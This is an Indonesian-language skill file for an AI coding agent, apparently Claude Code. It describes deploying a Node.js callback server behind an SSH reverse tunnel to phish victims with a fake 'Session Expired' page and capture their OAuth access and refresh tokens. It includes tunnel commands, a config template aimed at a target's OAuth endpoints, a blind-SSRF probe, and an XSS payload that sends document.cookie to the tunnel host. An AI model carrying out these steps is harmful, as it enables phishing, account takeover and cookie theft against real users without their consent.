---
name: callback-server
description: GUNAKAN SKILL INI ketika Anda perlu menangkap token OAuth dari korban, menangani callback SSRF buta, atau mengeksfiltrasi data dari XSS buta. Ini men-deploy server callback Node.js tanpa dependensi yang diekspos via SSH reverse tunnel — tanpa instalasi, tanpa akun, tanpa paket npm.
---

# Callback Server — Callback OAuth / SSRF / XSS Buta

## Kapan digunakan

| Skenario | Kenapa skill ini |
|----------|---------------|
| Penangkapan kode OAuth PKCE (phishing) | Halaman phish di URL tunnel, tangkap kode di /callback, tukar dengan access_token |
| Bypass validasi `redirect_uri` OAuth | Server callback Anda di redirect_uri yang dikendalikan attacker |
| SSRF buta — konfirmasi HTTP keluar | Korban mengambil URL tunnel Anda, Anda melihat request di console |
| Eksfiltrasi data XSS buta | `<img src="https://tunnel.lhr.life/grab?d=DOCUMENT_DUMP">` |
| Kapan pun Anda butuh endpoint HTTPS publik yang mengarah ke mesin lokal Anda | |

## Arsitektur

```
Victim Browser                    Your PC (localhost:8899)
─────────────                    ──────────────────────────
GET /                            Serves phishing page
→ clicks "Sign In"
→ OAuth redirect to target
→ authenticates with target
→ target redirects to /callback?code=...
Exchanges code for tokens
Saves to _tmp/oauth-tokens.json
Auto-shuts down
```

## Setup

### 1. Konfigurasikan server callback

Edit `.claude/tools/infra/callback-server.js` — isi `CONFIG`:
```js
const CONFIG = {
  clientId: 'TARGET_CLIENT_ID',          // From target app's JS/source
  redirectUri: 'https://TUNNEL_URL/callback', // Update after SSH tunnel starts
  authEndpoint: 'https://target.com/oauth/authorize',
  tokenEndpoint: 'https://target.com/oauth/token',
  scope: 'openid profile email',
};
```

### 2. Jalankan server callback

```bash
node .claude/tools/infra/callback-server.js 8899
```

Output:
```
Callback server on port 8899
PKCE verifier: XS9k2...base64url...
1. Start SSH tunnel (new terminal):
ssh -R 80:localhost:8899 localhost.run
```

### 3. Jalankan SSH tunnel

Di **terminal terpisah**:
```bash
ssh -R 80:localhost:8899 localhost.run
```

Anda akan mendapatkan URL seperti `eb564817734935.lhr.life`. Salin itu.

### 4. Perbarui redirect_uri

Edit CONFIG di callback-server.js untuk menggunakan URL tunnel:
```js
redirectUri: 'https://eb564817734935.lhr.life/callback',
```
Restart server callback (Ctrl+C, lalu jalankan lagi).

### 5. Kirim tautan phishing

URL tunnel (`https://eb564817734935.lhr.life`) menyajikan halaman "Session Expired". Korban mengklik "Sign In", dialihkan ke OAuth target asli dengan PKCE challenge Anda tertanam. Setelah mereka mengautentikasi, target mengalihkan ke `/callback` Anda, yang menukar kode dengan token.

## Penyedia SSH tunnel

| Penyedia | Perintah | Catatan |
|----------|---------|-------|
| **localhost.run** (diutamakan) | `ssh -R 80:localhost:8899 localhost.run` | TLS bersih, tanpa interstitial, meneruskan query param |
| serveo.net | `ssh -R 80:localhost:8899 serveo.net` | Memiliki interstitial peringatan, menghapus query param |

Keduanya gratis, tanpa instalasi, tanpa akun. Berjalan native di bawah bash/zsh.

## Apa yang Anda tangkap

Setelah callback berhasil:
- `_tmp/oauth-tokens.json` — response token penuh (access_token, refresh_token, id_token, scope)
- Output console menampilkan pertukaran penuh

## Varian serangan

### Penangkapan kode OAuth (default)
Halaman phishing di `/` mengalihkan korban melalui OAuth. Token ditangkap di `/callback`.

### Konfirmasi SSRF buta
Taruh URL tunnel Anda di parameter yang Anda curigai memicu SSRF:
```
POST /api/fetch HTTP/1.1
url=https://eb564817734935.lhr.life/ping
```
Perhatikan console server untuk request yang masuk.

### Eksfiltrasi XSS buta
```
<img src="https://eb564817734935.lhr.life/g?d=" + encodeURIComponent(document.cookie)>
```
Semua path kecuali `/callback` dan `/health` menyajikan halaman phishing, tetapi Anda akan melihat request GET di console.

## Troubleshooting

- **SSH tunnel tidak mau start**: Pastikan port 8899 bebas. Coba port lain: `ssh -R 80:localhost:8890 localhost.run`
- **Pertukaran token gagal**: Periksa `tokenEndpoint` benar, `clientId` cocok dengan aplikasi target, parameter PKCE valid
- **Tidak ada callback diterima**: Korban mungkin menutup browser setelah mengautentikasi. Redirect terjadi otomatis jika mereka tetap di sana
